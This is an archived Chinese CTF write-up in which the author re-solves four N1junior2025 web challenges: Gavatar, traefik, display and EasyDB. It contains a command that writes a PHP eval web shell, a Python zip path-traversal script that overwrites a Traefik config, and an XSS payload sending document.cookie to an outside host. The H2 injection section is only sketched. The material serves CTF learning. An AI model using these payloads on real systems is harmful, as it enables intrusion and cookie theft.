---
title: N1junior2025
author: D05TL3
blog_name: D05TL3's blog
blog_url: https://ml-hacker.github.io/
source_url: https://ml-hacker.github.io/posts/n1junior2025
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- delete blog
- 安全
- 博客
summary: CTF 比赛题目的解题思路与复现记录。
license: 版权归原作者所有
content_hash: sha256:46910916a808f033c0002641caeb7975033173e2dc9140c67afd426835cee75f
---

> **原文标题**：N1junior2025
> **作者 / 博客**：D05TL3（[D05TL3's blog](https://ml-hacker.github.io/)）
> **原文链接**：<https://ml-hacker.github.io/posts/n1junior2025>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 前言

最近比较忙，n1junior当时报名了没去打，现在来复现一下，感谢bao师傅提供的附件

## **Gavatar**

upload.php:

```tag
<?php
require_once 'common.php';

$user = getCurrentUser();
if (!$user) header('Location: index.php');

$avatarDir = __DIR__ . '/avatars';
if (!is_dir($avatarDir)) mkdir($avatarDir, 0755);

$avatarPath = "$avatarDir/{$user['id']}";

if (!empty($_FILES['avatar']['tmp_name'])) {
    $finfo = new finfo(FILEINFO_MIME_TYPE);
    if (!in_array($finfo->file($_FILES['avatar']['tmp_name']), ['image/jpeg', 'image/png', 'image/gif'])) {
        die('Invalid file type');
    }
    move_uploaded_file($_FILES['avatar']['tmp_name'], $avatarPath);
} elseif (!empty($_POST['url'])) {
    $image = @file_get_contents($_POST['url']);
    if ($image === false) die('Invalid URL');
    file_put_contents($avatarPath, $image);
}

header('Location: profile.php');
```

最后可以只传url，直接post传

![](./images/01.webp)

然后avatar.php

![](./images/02.webp)

可以正常读到

![](./images/03.webp)

但是dockerfile可以看见flag要rce才可以读到
无脑上cn-ext，用的珂字辈师傅的脚本：
<https://github.com/kezibei/php-filter-iconv/blob/main/README.md>
cmd = "echo '<?=@eval($_POST[1]);?>' > shell.php"

![](./images/04.webp)

## **traefik**

主要考了一个traefik的动态代理转发还有本地xff伪造。
我们通过查看doc可以看到traefik的动态配置是可以实时更新的。

![](./images/05.webp)

所以思路就是，上传一个config文件将dynamic配置给他覆盖掉将flag路由暴露出来。
首先看一下原本的配置怎么写的

```tag
# Dynamic configuration

http:
  services:
    proxy:
      loadBalancer:
        servers:
          - url: "http://127.0.0.1:8080"
  routers:
    index:
      rule: Path(`/public/index`)
      entrypoints: [web]
      service: proxy
    upload:
      rule: Path(`/public/upload`)
      entrypoints: [web]
      service: proxy
```

所以我们需要加一个路由

```tag
flag:
	rule: Path('/flag')
	entrypoints: [web]
	service: proxy
```

注意一下要写一个middlewares加一个hearder就行了
然后看到源码:

![](./images/06.webp)

上传后就解压

![](./images/07.webp)

没有校验，所以可以目录穿越，所以现在的思路就很清晰，上传一个文件目录穿越到config文件，覆盖然后将flag路由暴露出来最后伪造即可

```tag
from zipfile import ZipFile
import zipfile
import requests

binary=open("dynamic.yml","r").read()

with zipfile.ZipFile("test.zip", "w", zipfile.ZIP_DEFLATED) as zipf:
    zipf.writestr("./../../.config/dynamic.yml", binary)
    print(f"[+] ZIP 文件生成完成")

def upload():
	files = {"file": ("test.zip", open("test.zip", "rb"), "application/zip")}
	res = requests.post(url = "http://192.168.174.128/public/upload" ,files = files)

	if res.status_code == 200:
		print("文件上传成功！")

if __name__ == "__main__":
	upload()
	res = requests.get(url = "http://192.168.174.128/flag")
	print(res.text)
```

![](./images/08.webp)

## **display**

很明显的一道xss题，大家说挺好玩的我就来玩玩了
这里用了DOMpurify来对标签进行过滤，
hints:
用iframe嵌入子页面可以重新唤起DOM解析器解析script标签

先看一下index路由

```tag
    if (queryText) {
        const sanitizedText = sanitizeContent(atob(decodeURI(queryText)));

        if (sanitizedText.length > 0) {
            textInput.innerHTML = sanitizedText;             // 写入预览区
            contentDisplay.innerHTML = textInput.innerText;  // 写入效果显示区

            insertButton.disabled = false;
        } else {
            textInput.innerText = "Only allow h1, h2 tags and plain text";
        }
    }
```

用的是`textInput`文本作为输入，然后base64编码一下，测试：

![](./images/09.webp)

csp策略:

```tag
const csp = "script-src 'self'; object-src 'none'; base-uri 'none';";
```

index.js中设置了dompurify，限制了只能用h1和h2标签

![](./images/10.webp)

处理异常路由，也就是404页面

```tag
app.use((req, res) => {
  res.status(200).type('text/plain').send(`${decodeURI(req.path)} : invalid path`);
}); // 404 页面
```

所以其实就是打404页面然后让其解析为html即可。
文章： <https://www.justus.pw/writeups/sekai-ctf/tagless.html>
然后标签就用实体化编码绕过就行，因为是text
最后就是iframe+srcdoc

最后playload：
`&#60;iframe srcdoc="&#60;script src='**/fetch(`[http://ip/`+document.cookie);//'&#62;&#60;/script&#62;"&#62;`](http://ip/%60+document.cookie);//'&#62;&#60;/script&#62;%22&#62;%60)
当然这里的实体化编码也可以用别的方式来写，然后闭合前面的`/`也可以利用换行来绕。
但是不知道为什么我这里打bot打不通，但是index可以打的通，可能是环境问题

![](./images/11.webp)

bushi，刚写完这一段就能打通

![](./images/12.webp)

## **EasyDB**

来到我最不擅长的java了，但是总得面对吧，一步步来吧

```tag
DOCKER_BUILDKIT=1 docker-compose up -d
```

先起一个环境，去吃个饭，晚点来继续搞

很简单判断是H2数据库

login路由

![](./images/13.webp)

跟进看到有个query的地方

![](./images/14.webp)

executeQuery这里可以堆叠输入
黑名单：

![](./images/15.webp)

然后不会了，马上去补知识........
可以看到h2的配置文件

![](./images/16.webp)

然后网上看了大概有几种打法，还在学习中呜呜呜，但是这里是利用alies可以写一个方法来调用去弹shell或者其他操作，太晚了，该休息了.............
